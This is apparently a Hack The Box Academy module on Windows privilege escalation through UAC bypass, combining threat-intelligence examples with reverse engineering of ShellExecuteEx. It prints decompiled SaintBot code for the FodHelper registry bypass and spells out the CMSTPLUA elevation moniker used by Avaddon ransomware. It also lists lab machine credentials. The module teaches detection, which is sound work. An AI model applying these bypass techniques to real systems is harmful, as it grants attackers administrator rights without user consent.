<!-- htb-academy-module: 334 -->

# Introduction
---

## Privilege Escalation - Tactic TA0004 

Privilege escalation, described by Tactic [TA0004](https://attack.mitre.org/tactics/TA0004/), is defined as follows by MITRE ATT&CK:

_"Privilege Escalation consists of techniques that adversaries use to gain higher-level permissions on a system or network. Adversaries can often enter and explore a network with unprivileged access but require elevated permissions to follow through on their objectives. Common approaches are to take advantage of system weaknesses, misconfigurations, and vulnerabilities. Examples of elevated access include:_

- _SYSTEM/root level_
- _local administrator_
- _user account with admin-like access_
- _user accounts with access to specific system or perform specific function"_

---
## Privilege Escalation Techniques in the Wild

#### FodHelper Abuse for UAC Bypass

Privilege escalation is a fundamental phase in the attack lifecycle of threat actors and advanced persistent threats (APTs). One example is the group [Earth Lusca](https://attack.mitre.org/groups/G1006/) (G1006), a `sophisticated cyber-espionage and financially motivated threat actor` active since at least 2021. The group relies on classic social engineering techniques such as spear-phishing and watering-hole websites, the exploitation of public-facing server vulnerabilities, and a wide range of post-exploitation tools including Cobalt Strike, ShadowPad, Winnti, credential dumpers, and proxy or tunneling utilities to infiltrate systems, escalate privileges, move laterally, and exfiltrate data from high-value targets worldwide.

For privilege escalation, the group used the [FodHelper UAC bypass technique](https://www.elastic.co/security-labs/exploring-windows-uac-bypasses-techniques-and-detection-strategies#uac-bypass-methods), which allowed them to elevate privileges on a compromised Windows host and execute payloads with administrative rights `without triggering a visible User Account Control prompt`. This approach preserved stealth, reduced the chance of user or defender detection, and enabled them to install backdoors, manipulate services, and harvest credentials more efficiently as part of their intrusion chain. Other malware families, such as [KOCTOPUS](https://attack.mitre.org/software/S0669/) (S0669), used by [LazyScripter](https://attack.mitre.org/groups/G0140/) (G0140), and [Raspberry Robin](https://www.checkpoint.com/cyber-hub/threat-prevention/what-is-malware/raspberry-robin-malware/), used by the threat actor Storm-0856, also relied on the same FodHelper abuse technique to bypass UAC.

According to [this Unit42 report from February 2022](https://unit42.paloaltonetworks.com/ukraine-targeted-outsteel-saintbot/), the malware known as [SaintBot](https://attack.mitre.org/software/S1018/) (S1018), attributed to the Russian threat actor [Saint Bear](https://attack.mitre.org/groups/G1031/) (G1031), begins execution inside a temporary process spawned by its initial loader after being decrypted and extracted. It first performs anti-analysis checks, including anti-VM and sandbox evasion techniques, before extracting its main payload. SaintBot then injects itself into `msbuild.exe` using classic memory injection methods such as `VirtualAllocEx`, `WriteProcessMemory`, and `SetThreadContext`. 


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The modules <a href="https://academy.hackthebox.com/course/preview/process-injection-attacks-and-detection">Process Injection Attacks and Detection</a> and <a href="https://academy.hackthebox.com/course/preview/introduction-to-dynamic-analysis-with-windbg">Introduction to Dynamic Analysis with WinDbg</a> cover process injection on Windows from both offensive and defensive perspectives.
</p>
    </div>
</div>

Once inside `msbuild.exe`, the malware checks whether it is already running under the process name `dfrgui.exe` (the legitimate Windows Defragment and Optimize Drives GUI executable). If not, it launches a clean instance of `dfrgui.exe` from the system directory, injects its code into this new process (typically via `NtQueueApcThread` or similar APC queuing techniques), and then causes the original `msbuild.exe` hosting process to exit. After successfully relocating to `dfrgui.exe`, SaintBot verifies whether it has administrative privileges; if it does not, it attempts to bypass UAC by exploiting the known auto-elevation vulnerability in `fodhelper.exe`, as shown below. The decompilation output was sourced from the [Unit42 report](https://unit42.paloaltonetworks.com/ukraine-targeted-outsteel-saintbot/). 

```cpp
v1 = sub_1385066();
v2 = returnFolderPaths(6);                        // CSIDL_SYSTEM

createNewString(File, 0x208u, (int)v2);
appendToString(File, 0x208u, (int)asc_13871C6);
appendToString(File, 0x208u, (int)aFodhelperExe);  // fodhelper.exe
appendToString(File, 0x208u, (int)aFodhelperExe);  // fodhelper.exe

Key = wrapNtCreateKey((int)aSoftwareClasses_1);    // \Software\Classes\ms-settings
NtClose(Key);

v4 = wrapNtCreateKey((int)aSoftwareClasses_2);     // \Software\Classes\ms-settings\Shell
NtClose(v4);

v5 = wrapNtCreateKey((int)aSoftwareClasses_3);     // \Software\Classes\ms-settings\Shell\Open
NtClose(v5);

v6 = wrapNtCreateKey((int)aSoftwareClasses_0);
RtlInitUnicodeString(&ValueName, SourceString);    // "DelegateExecute"
RtlInitUnicodeString(&v11, &keyValue);             // L""
NtSetValueKey(v6, &ValueName, 0, REG_SZ, &keyValue, 0);

v7 = sub_1385D29(v1);
if (NtSetValueKey(v6, &v11, 0, REG_SZ, v1, 2 * v7) >= 0)
{
    if (NtSetValueKey(v6, &v11, 0, REG_SZ, v1, 2 * v7) >= 0)
    {
        if (Wow64DisableWow64FsRedirection)
        {
            Wow64DisableWow64FsRedirection(&OldValue);
            ShellExecuteW(NULL, Operation, File, NULL, NULL, SW_SHOW);
            ShellExecuteW(NULL, Operation, File, NULL, NULL, SW_SHOW);
            if (Wow64RevertWow64FsRedirection)
                Wow64RevertWow64FsRedirection(&OldValue);
        }
        Sleep(0x27110u);
    }
}
NtClose(v6);
```

#### UAC Bypass via COM Object Abuse

As we will see several times in this module, COM objects are frequently abused to achieve privilege escalation. One example is [Avaddon](https://attack.mitre.org/software/S0640/), a Windows-based ransomware-as-a-service (RaaS) strain that appeared in 2020 and has been used in large-scale ransomware campaigns to encrypt data, steal sensitive information for double extortion, and disrupt victim systems. To increase its impact after initial execution, Avaddon deliberately elevates its privileges on the compromised host by bypassing UAC through abuse of a legitimate Windows COM interface. More precisely, it abuses the `CMSTPLUA` COM object (`CLSID {3E5FC7F9-9A51-4367-9063-A120244FBEC7}`) ([T1218.003](https://attack.mitre.org/techniques/T1218/003/)) via the [CoGetObject](https://learn.microsoft.com/en-us/windows/win32/api/objbase/nf-objbase-cogetobject) API to spawn elevated COM processes such as `dllhost.exe` without displaying a UAC prompt.

[The following research paper](https://arxiv.org/pdf/2102.04796), written by Javier Yuste and Sergio Pastrana, explains Avaddon’s mode of operation, in particular how this ransomware abuses the COM interface to trigger the creation of a process with elevated privileges:

1. The malware first decrypts three strings embedded in its binary:

   * A **CLSID** (`{3E5FC7F9‑9A51‑4367‑9063‑A120244FBEC7}`) that identifies the **CMSTPLUA** COM class.
   * An **IID** (`{6EDD6D74‑C007‑4E75‑B76A‑E5740995E24C}`) that identifies the **ICMLuaUtil** interface.
   * The **COM elevation moniker prefix** `"Elevation:Administrator!new:"`, which tells Windows to create an elevated instance of a COM object. 

2. The malware concatenates the prefix with the CMSTPLUA CLSID to form a COM moniker string as follows:

```
   Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}
```

   This string tells Windows, “create a new elevated instance of this COM object as Administrator”. 

3. It calls [CoGetObject()](https://learn.microsoft.com/en-us/windows/win32/api/objbase/nf-objbase-cogetobject) with that moniker and the ICMLuaUtil IID. That function asks the COM subsystem to instantiate the requested object with `elevation` using the system’s built‑in mechanism for elevated COM objects. If successful, `CoGetObject()` returns a pointer to a `ICMLuaUtil` COM interface with elevated rights.

4. Once the interface pointer is obtained, the malware calls the COM object’s **`ShellExec`** method (via `lpVtbl->ShellExec`) and passes the path of its own executable. This causes a `new elevated process` to be launched (often via `dllhost.exe` hosting the COM object), running the ransomware with `administrator privileges`. 

5. Since the elevation happens through a legitimate Windows COM activation path, no UAC consent prompt is shown.

The scope of this module is therefore to deeply explore the internals of the mechanisms abused by the arsenal and tooling commonly used during privilege escalation tasks, and to examine in detail how exploits operate and which parts of their modus operandi provide one or more opportunities for detection.

---
## Module VMs

This module includes four virtual machines: three running Windows Server 2022 and one running Windows Server 2025. Each machine has a built-in Administrator account, as well as a standard user account that belongs to the Administrators group and must pass `UAC` to obtain full administrative privileges.

The users and credentials for each machine are listed below. All Windows Server 2022 machines share the same user accounts and credentials.

| **Machine**               | **Version**          | **Credentials**                                   |
|---------------------------|----------------------|---------------------------------------------------|
| `ACADEMY-PETA-ACCESSTOKENS`    | Windows Server 2022  | Administrator:Passw0rd!<br>kevin:H72dkI0          |
| `ACADEMY-PETA-SRVCACC`   | Windows Server 2022  | Administrator:Passw0rd!<br>kevin:H72dkI0          |
| `ACADEMY-PETA-UAC`             | Windows Server 2022  | Administrator:Passw0rd!<br>kevin:H72dkI0          |
| `ACADEMY-PETA-WINSRV25`        | Windows Server 2025  | Administrator:Welcome1<br>jake:O6HrrY             |

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note: When a task requires you to use both user sessions at the same time (Administrator account and local account), you can use <code>runas</code> instead of opening two RDP sessions simultaneously.</p>
    </div>
</div>

Each machine includes all the tools required to follow along with each section, especially for analysis, traffic capture, reverse engineering, and debugging tasks. The machines therefore include tools such as Wireshark, IDA Free, WinDbg, Process Hacker, and others. This module focuses heavily on reverse engineering Windows DLLs, as well as drivers and executables.

---
## Splunk Instances

The machines `ACADEMY-PETA-ACCESSTOKENS`, `ACADEMY-PETA-SERVICEACCESC`, and `ACADEMY-PETA-UAC` each include a dedicated Splunk instance.

On the `ACADEMY-PETA-ACCESSTOKENS`, `ACADEMY-PETA-SERVICEACCESC`, and `ACADEMY-PETA-UAC` machines, a Splunk instance can be started by running the following command:

```shell
C:\> "C:\Program Files\Splunk\bin\splunk.exe" start
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>. for which inbound and outbound traffic is allowed. You can then access the Splunk web interface from your browser outside of the RDP session at <code>http://10.XX.XX.XX:8000/en-US/app/search/</code>.</p>
    </div>
</div>

Splunk will allow you to test the presented detection rules and to investigate and aggregate all collected data.

![Splunk Enterprise “New Search” with Sysmon query EventCode=1 ParentUser="NT AUTHORITY\\SYSTEM"; results table shows 3 process‑creation events on host WS‑1 where user SYSTEM runs powershell -nop -w hidden -enc … and cmd.exe /c powershell -nop -w hidden -enc … (encoded command shown).](images/module-334-001.png)


# User Access Control - T1548.002
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>".
				   Then, let's RDP into the Target IP using the provided credentials.
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **Microsoft.PowerShell.Commands.Management.dll**: `C:\Users\Administrator\Desktop\Executables Reverse\Microsoft.PowerShell.Commands.Management.dll`
- **shell32.dll.i64**: `C:\Users\Administrator\Desktop\Executables Reverse\shell32.dll.i64`
- **windows.storage.dll.i64**: `C:\Users\Administrator\Desktop\Executables Reverse\windows.storage.dll.i64`
- **dnSpy.exe**: `C:\Users\Administrator\Desktop\dnSpy-net-win64\dnSpy.exe`
- **ProcessHacker.exe**: `C:\Program Files\Process Hacker 2\ProcessHacker.exe`

---

## User Access Control

On Windows, [User Account Control (UAC)](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/user-account-control/) ensures that users operate under a standard user account by default. Processes launched with this standard user token can only perform actions allowed for standard users. For instance, Windows Explorer runs with standard permissions, and any application launched from it inherits the same permissions. When a user tries to perform an action requiring administrative privileges, UAC displays a consent dialog called the `elevation prompt`:

![GIF showcasing the execution of 'mmc.exe' in Command Prompt, which opens UAC window of Microsft Management Console.](images/module-334-011.gif)

<br>

UAC provides four notification levels, configured via registry values under `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`.

| UAC Slider Level                                                              | Description                                                                                    | `EnableLUA` | `PromptOnSecureDesktop` | `ConsentPromptBehaviorAdmin` |
| ----------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------- | ----------- | ----------------------- | ---------------------------- |
| **Always notify (max security)**                                              | Always prompt; elevation requires explicit user consent.                                       | **1**       | **1**                   | **2**                        |
| **Notify me only when programs try to make changes to my computer (default)** | Prompt for non-Windows binaries; system changes prompt, but Windows settings do not prompt.    | **1**       | **1**                   | **5**                        |
| **Notify me when programs try to make changes … (do not dim desktop)**        | Same as previous, but prompt is displayed on the normal desktop instead of the secure desktop. | **1**       | **0**                   | **5**                        |
| **Never notify (disable UAC prompts)**                                        | No elevation prompts; elevation occurs silently for administrative tasks, effectively disabling UAC's consent/credential prompts. | **0** | *Irrelevant* | **0** |

When an administrator logs on, two separate access tokens are created: a standard `User Access Token` and an `Administrator Access Token`. The standard user access token:

* Contains the same user-specific information as the administrator token but excludes administrative Windows privileges and SIDs
* Is used to launch applications that do not require administrative rights
* Is used to display the desktop by running `explorer.exe`, which acts as the parent process. All user-launched processes inherit this token, so applications run with standard user privileges unless the user provides consent or credentials to elevate them

Start by launching two instances of `cmd.exe`. Run the first `cmd.exe` as a regular user:

![Windows Command Prompt showing banner “Microsoft Windows [Version 10.0.19041.264]” and a C:\Users\Kevin> prompt, with the line FLARE Tue 05/28/2024 22:00:50.73.](images/module-334-010.png)<br>

Next, use **Run as administrator** to launch the second `cmd.exe` with administrative privileges. When the UAC dialog appears, click `Yes` to approve elevation:

![User Account Control prompt asking to allow Windows Command Processor (verified publisher: Microsoft Windows) to make changes to the device, with Yes and No buttons.](images/module-334-009.png)<br>

After approving the elevation, `cmd.exe` runs with the title **Administrator: Command Prompt**:

![Administrator Command Prompt showing Windows version banner, timestamp FLARE Tue 05/28/2024 22:01:52.78, and the prompt C:\Windows\system32>.](images/module-334-008.png)<br>

Using [Process Hacker](https://sourceforge.net/projects/processhacker/) to inspect running processes, the `cmd.exe` launched as a regular user shows a `Medium Integrity Level`, while the `cmd.exe` launched as administrator shows a `High Integrity Level`:

![Process Hacker (Administrator) showing explorer.exe (PID 3672) with child processes vm3dservice.exe, vmtoolsd.exe, ProcessHacker.exe, and two cmd.exe instances—one Medium integrity (PID 2996) and one High integrity (PID 2524).](images/module-334-007.png)<br>

Windows enforces process protection through integrity levels, which indicate trust:

* A `high integrity` process can perform system-level modifications, such as running `diskmgmt.msc`.
* A `medium integrity` process is typical for standard user applications.
* A `low integrity` process is heavily restricted and often sandboxed (for example, certain browser or helper processes).

In Process Hacker, right-click a `cmd.exe` process and select **Properties** or select it and press Enter:

![Process Hacker right‑click context menu with Properties highlighted (shortcut Enter), plus options Send to, Open file location, Copy, and Copy “Name”.](images/module-334-006.png)<br>

Navigate to the Token tab:

![Process Hacker “cmd.exe (2996) Properties” on the Token tab: user DESKTOP-ALFBT6F\Kevin, Elevated: No, showing group memberships and privileges (e.g., SeChangeNotifyPrivilege Default Enabled; others like SeShutdownPrivilege Disabled).](images/module-334-005.png)<br>

Do the same for the second `cmd.exe` to compare token information. The administrator `cmd.exe` shows the `Elevated` property as _Yes_ and has significantly more privileges than the regular user process:

![Two Process Hacker “cmd.exe Properties” windows on the Token tab comparing integrity: left cmd.exe (PID 2996) user DESKTOP-ALFBT6F\Kevin, Elevated: No, with limited privileges; right cmd.exe (PID 2524) same user, Elevated: Yes, showing many additional privileges (highlighted list).](images/module-334-004.png)<br>

Click the Advanced button for both processes. The **BUILTIN\Administrator** is the token owner for the elevated `cmd.exe`, while the regular user owns the standard process:

![Two “Token Properties” dialogs comparing the same user (DESKTOP-ALFBT6F\Kevin): left token Elevated: No (virtualization disabled); right token Elevated: Yes with owner BUILTIN\Administrators (virtualization not allowed).](images/module-334-003.png)<br>

Launching `cmd.exe` via **Run as Administrator** causes `Explorer.exe` to call the ShellExecute API with the **runas** verb, triggering the Application Information Service (AppInfo) to display the `Consent.exe` dialog. Once approved, AppInfo uses [`CreateProcessAsUser`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessasusera) to start `cmd.exe` with the administrator access token. AppInfo sets the parent process to the original process that triggered the service:

![Diagram of UAC elevation flow: Explorer (regular user) calls ShellExecute to AppInfo Service, which communicates with consent.exe (SYSTEM) and then uses CreateProcessAsUser to start cmd.exe (administrator); cmd.exe is shown re‑parented to Explorer.](images/module-334-002.png)<br>

---
## Start-Process RunAs

PowerShell can launch processes with elevated permissions using the `Start-Process` cmdlet and the `-Verb RunAs` parameter:

```powershell
PS C:\> Start-Process cmd.exe -Verb RunAs
```

`Start-Process`, like many PowerShell commands, is implemented in the .NET library `Microsoft.PowerShell.Commands.Management.dll`. To analyze it, use [dnSpy](https://github.com/dnSpy/dnSpy), a debugger and .NET assembly editor. Load the assembly by dragging it into Assembly Explorer or via `File -> Open`:

![dnSpy showing decompiled C# for Microsoft.PowerShell.Commands.Management.dll, highlighting assembly metadata (e.g., version 3.0.0.0 and “Microsoft Windows PowerShell Management Commands”).](images/module-334-013.png)<br>

In Assembly Explorer, navigate to `Microsoft.PowerShell.Commands.Management` (Version 3.0.0.0) → `Microsoft.PowerShell.Commands.Management.dll` → `Microsoft.PowerShell.Commands` → `StartProcessCommand`, which contains the `Start-Process` implementation:

![dnSpy showing decompiled C# for PowerShell StartProcessCommand (Microsoft.PowerShell.Commands): left pane lists class members; right pane shows Start-Process cmdlet definition and properties (e.g., FilePath).](images/module-334-012.png)<br>

At line 297 of the disassembly output, execution begins with the `BeginProcessing` method, which initializes a [`ProcessStartInfo`](https://learn.microsoft.com/en-us/dotnet/api/system.diagnostics.processstartinfo?view=net-10.0) instance:

```cs
// <SNIP>

		// Token: 0x06000514 RID: 1300 RVA: 0x0001134C File Offset: 0x0000F54C
		protected override void BeginProcessing()
		{
			ProcessStartInfo processStartInfo = new ProcessStartInfo();    <------
			string empty = string.Empty;
			try
			{
				CommandInfo commandInfo = CommandDiscovery.LookupCommandInfo(this._path, CommandTypes.ExternalScript | CommandTypes.Application, SearchResolutionOptions.None, CommandOrigin.Internal, base.Context);
				processStartInfo.FileName = commandInfo.Definition;
			}
			catch (CommandNotFoundException)
			{
				processStartInfo.FileName = this._path;
			}
			if (this._argumentlist != null)
			{
				StringBuilder stringBuilder = new StringBuilder();
				foreach (string value in this._argumentlist)
				{
					stringBuilder.Append(value);
					stringBuilder.Append(' ');
				}

// <SNIP>
```

Click the class name to inspect `ProcessStartInfo`. By default, it sets `UseShellExecute` to true at line 251:

```cs
// Token: 0x17000BD4 RID: 3028
		// (get) Token: 0x06003070 RID: 12400 RVA: 0x000DB0F2 File Offset: 0x000D92F2
		// (set) Token: 0x06003071 RID: 12401 RVA: 0x000DB0FA File Offset: 0x000D92FA
		[DefaultValue(true)]
		[MonitoringDescription("ProcessUseShellExecute")]
		[NotifyParentProperty(true)]
		public bool UseShellExecute
		{
			get
			{
				return this.useShellExecute;
			}
			set
			{
				this.useShellExecute = value;
			}
		}
```

This property determines whether to start a process using [`ShellExecuteEx`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-shellexecuteexa) or [`CreateProcess`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessa). This can be observed by inspecting the `Start` method (`StartProcessCommand.start(ProcessStartInfo)`), which checks whether `UseShellExecute` is set to `true` before launching the process via `ShellExecuteEx`.

```c
// Microsoft.PowerShell.Commands.StartProcessCommand
// Token: 0x0600051A RID: 1306 RVA: 0x00011DF8 File Offset: 0x0000FFF8
private Process start(ProcessStartInfo startInfo)
{
	Process result;
	if (startInfo.UseShellExecute)
	{
		result = this.StartWithShellExecute(startInfo);
	}
	else
	{
		result = this.StartWithCreateProcess(startInfo);
	}
	return result;
}

```
---
## ShellExecuteEx

[`ShellExecuteEx`](https://learn.microsoft.com/en-us/windows/win32/shell/launch) performs an operation specified by the Verb on a given file. For example, the `open` verb launches an executable. `ShellExecuteExA` calls [`ShellExecuteExW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-shellexecuteexw), implemented in `shell32.dll`.

Internally, `ShellExecuteExW` invokes `ShellExecuteNormal` and `CShellExecute` methods, which then call `CBindAndInvokeStaticVerb::Execute` and `CInvokeCreateProcessVerb::Launch` in `windows.storage.dll` through COM. We will therefore briefly examine the COM interactions triggered by the function call chain following `ShellExecuteEx` and analyze the role played by the specific COM objects involved. This provides an initial view of COM, an important Windows mechanism that is also abused for privilege elevation.

We can now open IDA to inspect in detail what occurs once `ShellExecuteW` is invoked on the `shell32.dll` side. `ShellExecuteExA` is the ANSI wrapper around `ShellExecuteExW`. It validates the [`SHELLEXECUTEINFOA`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/ns-shellapi-shellexecuteinfoa) structure, clears temporary buffers, and uses `CSEIThunkW::Thunk` to convert the ANSI `pExecInfo` into a Unicode [`SHELLEXECUTEINFOW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/ns-shellapi-shellexecuteinfow) structure. If the conversion succeeds, it calls `ShellExecuteExW`.

```c
BOOL __stdcall ShellExecuteExA(SHELLEXECUTEINFOA *pExecInfo)
{
  int v3; // edi
  SHELLEXECUTEINFOW pExecInfoa; // [rsp+20h] [rbp-98h] BYREF
  HLOCAL hMem[2]; // [rsp+90h] [rbp-28h]

  if ( pExecInfo->cbSize == 112 )
  {
    *(_OWORD *)hMem = 0i64;
    memset_0(&pExecInfoa, 0, sizeof(pExecInfoa));
    v3 = CSEIThunkW::Thunk((CSEIThunkW *)&pExecInfoa, pExecInfo);
    if ( v3 )
    {
      v3 = ShellExecuteExW(&pExecInfoa);
      pExecInfo->hInstApp = pExecInfoa.hInstApp;
      pExecInfo->hProcess = pExecInfoa.hProcess;
    }
    else
    {
      pExecInfo->hInstApp = (HINSTANCE)8;
      SetLastError(0xEu);
    }
    LocalFree(hMem[0]);
    LocalFree(hMem[1]);
    return v3;
  }
  else
  {
    pExecInfo->hInstApp = (HINSTANCE)5;
    SetLastError(5u);
    return 0;
  }
}
```

At line 55 of the `ShellExecuteExW` decompilation output in IDA, there is a call to the `ShellExecuteNormal` function:

```c
BOOL __stdcall ShellExecuteExW(SHELLEXECUTEINFOW *pExecInfo)
{
// <SNIP>

    ShellExecuteProvider::ShellExecuteExW::StartActivity((ShellExecuteProvider::ShellExecuteExW *)&v12, pExecInfo);
    fMask = pExecInfo->fMask;
    if ( (fMask & 0x100100) == 0 && (unsigned int)InRunDllProcess() )
      pExecInfo->fMask |= 0x2000100u;
    v4 = ShellExecuteNormal(pExecInfo);   <---
    hInstApp = pExecInfo->hInstApp;
    pExecInfo->fMask = fMask;
    v6 = v4;

// <SNIP>
}
```

At line 39 in `ShellExecuteNormal`, the function calls the `ExecuteNormal` method of the `CShellExecute` class:

```c
__int64 __fastcall ShellExecuteNormal(struct _SHELLEXECUTEINFOW *a1)
{
   // <SNIP>

      v8 = 0i64;
    if ( v8 )
    {
      CShellExecute::ExecuteNormal(v8, a1);
      v9 = CShellExecute::Finalize(v8, a1);
      CShellExecute::Release(v8);
    }

// <SNIP>
}
```

`CShellExecute::ExecuteNormal` in turn calls the `_DoExecute` method of the same class at line 132:

```c
void __fastcall CShellExecute::ExecuteNormal(IUnknown *this, struct _SHELLEXECUTEINFOW *a2)
{
// <SNIP>

 if ( !CShellExecute::_ShouldCreateBackgroundThread((CShellExecute *)this) )
  {
    v10 = SHCoInitialize();
    if ( v10 >= 0 )
      CShellExecute::_DoExecute(this);
    if ( !v10 )
      CoUninitialize();
    goto LABEL_19;

// <SNIP>
}
```

`_DoExecute` invokes the `_ExecuteAssoc` method at line 56.

```c
void __fastcall CShellExecute::_DoExecute(IUnknown *punkSite)
{
// <SNIP>

          v6 = CShellExecute::_InvokeCtxMenu((CShellExecute *)punkSite);
          goto LABEL_12;
        }
LABEL_11:
        v6 = CShellExecute::_ExecuteAssoc(v5, v22);
LABEL_12:
        v7 = v6;

// <SNIP>
}
```

Execution of the console in administrator mode is handled by the method `CInvokeCreateProcessVerb::Launch` in `windows.storage.dll`. If a breakpoint is set on this method and the call stack is inspected at the time of invocation, we observe a transition from `CShellExecute::_ExecuteAssoc+0x135` in `shell32.dll` to `CBindAndInvokeStaticVerb::Execute` in `windows.storage.dll`, which then leads to `CBindAndInvokeStaticVerb::Launch` in the same module.

Let us prepare in advance and set a breakpoint in WinDbg on the function `windows_storage!CInvokeCreateProcessVerb::Launch` while debugging a `powershell.exe` process. The breakpoint is triggered once the command `Start-Process cmd.exe -Verb RunAs` is executed in `powershell.exe`:


```shell
0:018> .reload windows.storage.dll

0:018> bp windows_storage!CInvokeCreateProcessVerb::Launch

0:018> g
Breakpoint 0 hit
windows_storage!CInvokeCreateProcessVerb::Launch:
00007fff`8315aa64 48895c2408      mov     qword ptr [rsp+8],rbx ss:00000042`5aa8d9c0=0000015d77440710

0:014> k9
 # Child-SP          RetAddr               Call Site
00 00000042`5aa8d9b8 00007fff`8315aa3d     windows_storage!CInvokeCreateProcessVerb::Launch
01 00000042`5aa8d9c0 00007fff`830a403a     windows_storage!CInvokeCreateProcessVerb::Execute+0x5d
02 00000042`5aa8da00 00007fff`830a3665     windows_storage!CBindAndInvokeStaticVerb::InitAndCallExecute+0x19a
03 00000042`5aa8da80 00007fff`83081ed3     windows_storage!CBindAndInvokeStaticVerb::TryCreateProcessDdeHandler+0x59
04 00000042`5aa8db00 00007fff`8b6b5911     windows_storage!CBindAndInvokeStaticVerb::Execute+0x1e3
05 00000042`5aa8de20 00007fff`8b6b6611     shell32!CShellExecute::_ExecuteAssoc+0x135
06 00000042`5aa8de90 00007fff`8b6b7033     shell32!CShellExecute::_DoExecute+0xd9
07 00000042`5aa8df00 00007fff`8b6b6457     shell32!CShellExecute::ExecuteNormal+0x193
08 00000042`5aa8e0d0 00007fff`8b6b631e     shell32!ShellExecuteNormal+0xcb

```

At line 44 of the `_ExecuteAssoc` method in `CShellExecute` (`shell32.dll`), a function pointer stored in "`pUnk1->lpVtbl + 9`" is called with `pUnk1` as its argument, which involves some [COM](https://learn.microsoft.com/en-us/windows/win32/com/component-object-model--com--portal)-based machinery. This is the point where `windows_storage!CBindAndInvokeStaticVerb::Execute` is invoked. Let us examine this more closely inside `_ExecuteAssoc`, which acts as a "bridge" between `shell32.dll` and `windows.storage.dll`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that a few function and variable names have been relabeled in the following decompilation output.</p>
    </div>
</div>

```c
__int64 __fastcall CShellExecute::_ExecuteAssoc(
        IUnknown *punkSite,
        int (__fastcall ***assocArray)(struct IAssociationArray *, GUID *, __int64 *))
{
  int (__fastcall *vTableFirstFunction)(_QWORD, GUID *, __int64 *); // rbx
  __int64 v5; // rbx
  void (__fastcall *funcOffset20h)(__int64, IUnknown **); // rdi
  int (__fastcall *v7)(struct IAssociationArray *, GUID *, __int64 *); // rbx
  int inited; // ebx
  IUnknown *pUnk1; // [rsp+30h] [rbp-20h] BYREF
  IUnknown *pUnk2; // [rsp+38h] [rbp-18h] BYREF
  __int64 v12; // [rsp+40h] [rbp-10h] BYREF

  pUnk2 = 0i64;
  v12 = 0i64;
  vTableFirstFunction = (int (__fastcall *)(_QWORD, GUID *, __int64 *))**assocArray;
  Microsoft::WRL::ComPtr<IKnownFolderProperties>::InternalRelease(&v12);
  if ( vTableFirstFunction(assocArray, &GUID_d8820afb_ada1_45db_bd57_cf29047ee2bf, &v12) >= 0 )// Call to windows_storage!CAssocArray::QueryInterface
  {
    v5 = v12;
    funcOffset20h = *(void (__fastcall **)(__int64, IUnknown **))(*(_QWORD *)v12 + 0x20i64);
    Microsoft::WRL::ComPtr<IKnownFolderProperties>::InternalRelease((__int64 *)&pUnk2);
    funcOffset20h(v5, &pUnk2);                  // Call to windows_storage!CAssocArray::GetList
  }
  IUnknown_SetSite(pUnk2, punkSite);
  pUnk1 = 0i64;
  v7 = (*assocArray)[8];
  Microsoft::WRL::ComPtr<IKnownFolderProperties>::InternalRelease((__int64 *)&pUnk1);
  inited = ((__int64 (__fastcall *)(int (__fastcall ***)(struct IAssociationArray *, GUID *, __int64 *), __int64, __int64 *, GUID *, IUnknown **))v7)(
             assocArray,
             0x2200010i64,
             punkSite[0xD].lpVtbl,
             &GUID_7f9185b0_cb92_43c5_80a9_92277a4f7b54,
             &pUnk1);                           // Call to windows_storage!CAssocArray::QueryObject
  if ( inited >= 0 )
  {
    inited = CShellExecute::_InitCommandExec((CShellExecute *)punkSite, pUnk1, (struct IAssociationArray *)assocArray);
    if ( inited >= 0 )
    {
      IUnknown_SetSite(pUnk1, punkSite);
      inited = (*((__int64 (__fastcall **)(IUnknown *))pUnk1->lpVtbl + 9))(pUnk1);// Call to windows_storage!CBindAndInvokeStaticVerb::Execute
      IUnknown_SetSite(pUnk1, 0i64);
    }
  }
  IUnknown_SetSite(pUnk2, 0i64);
  Microsoft::WRL::ComPtr<IKnownFolderProperties>::InternalRelease((__int64 *)&pUnk1);
  Microsoft::WRL::ComPtr<IKnownFolderProperties>::InternalRelease(&v12);
  Microsoft::WRL::ComPtr<IKnownFolderProperties>::InternalRelease((__int64 *)&pUnk2);
  return (unsigned int)inited;
}
```

`CShellExecute::_ExecuteAssoc` begins by initializing several `IUnknown` pointers (`pUnk1`, `pUnk2`, `v12`) to `NULL`. These pointers serve as COM object references that will be populated later during interface queries and method calls.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><a href="https://learn.microsoft.com/en-us/windows/win32/api/unknwn/nn-unknwn-iunknown"><code>IUnknown</code></a> provides three essential methods: <a href="https://learn.microsoft.com/en-us/windows/win32/api/unknwn/nf-unknwn-iunknown-queryinterface(q)"><code>QueryInterface</code></a>, <a href="https://learn.microsoft.com/en-us/windows/win32/api/unknwn/nf-unknwn-iunknown-addref"><code>AddRef</code></a>, and <a href="https://learn.microsoft.com/en-us/windows/win32/api/unknwn/nf-unknwn-iunknown-release"><code>Release</code></a>. <code>QueryInterface</code> requests a specific interface from a COM object using its GUID. <code>AddRef</code> increments the reference count, and <code>Release</code> decrements it to manage the object's lifecycle.</p>
    </div>
</div>

The first action retrieves the address of the first function in the `assocArray` vtable:

```cpp
vTableFirstFunction = (int (__fastcall *)(_QWORD, GUID *, __int64 *))**assocArray;
```

